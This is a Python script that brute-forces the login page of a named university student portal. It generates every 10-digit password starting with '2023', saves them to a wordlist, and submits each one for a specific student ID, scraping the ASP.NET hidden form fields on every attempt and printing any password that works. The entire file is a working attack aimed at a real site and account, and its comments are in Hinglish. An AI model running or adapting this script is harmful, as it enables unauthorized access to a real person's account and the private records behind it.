# full_brute_force_aspnet.py
import os
import requests
from itertools import product
from bs4 import BeautifulSoup

URL = "https://sms.iul.ac.in/Student/login.aspx"  # tumhara target URL
USERNAME = "2300100984"  # example username
FAIL_STRING = "Invalid username or password"  # agar error message alag hai, update karna

def generate_passwords(prefix="2023", length=10):
    digits = "0123456789"
    variable_len = length - len(prefix)
    for combo in product(digits, repeat=variable_len):
        yield prefix + "".join(combo)

def save_passwords(file_path, prefix="2023", length=10):
    os.makedirs(os.path.dirname(file_path), exist_ok=True)
    with open(file_path, "w") as f:
        for pwd in generate_passwords(prefix, length):
            f.write(pwd + "\n")
    return file_path

def get_hidden_fields(session):
    """Fetch __VIEWSTATE, __EVENTVALIDATOR, __VIEWSTATEGENERATOR dynamically"""
    r = session.get(URL)
    soup = BeautifulSoup(r.text, "html.parser")
    viewstate = soup.find("input", {"id": "__VIEWSTATE"})["value"]
    viewstategen = soup.find("input", {"id": "__VIEWSTATEGENERATOR"})["value"]
    eventval = soup.find("input", {"id": "__EVENTVALIDATION"})["value"]
    return viewstate, viewstategen, eventval

def attempt_login(session, password):
    viewstate, viewstategen, eventval = get_hidden_fields(session)
    data = {
        "__VIEWSTATE": viewstate,
        "__VIEWSTATEGENERATOR": viewstategen,
        "__EVENTVALIDATION": eventval,
        "txtun": USERNAME,
        "txtpass": password,
        "btnlog": "LOGIN"
    }
    r = session.post(URL, data=data)
    if FAIL_STRING not in r.text:
        print(f"[+] SUCCESS: {USERNAME}:{password}")
        return True
    return False

def brute_force_from_file(file_path):
    session = requests.Session()
    last_success = None  # yahan last successful login store hoga

    with open(file_path, "r") as f:
        for line in f:
            password = line.strip()
            print(f"Trying password: {password}")
            if attempt_login(session, password):
                last_success = password  # last successful password update

    if last_success:
        print(f"\n[FINAL SUCCESS] {USERNAME}:{last_success}")
    else:
        print("\nNo successful login found.")



if __name__ == "__main__":
    wordlist = save_passwords("output/passwords.txt", "2023", 10)
    brute_force_from_file(wordlist)
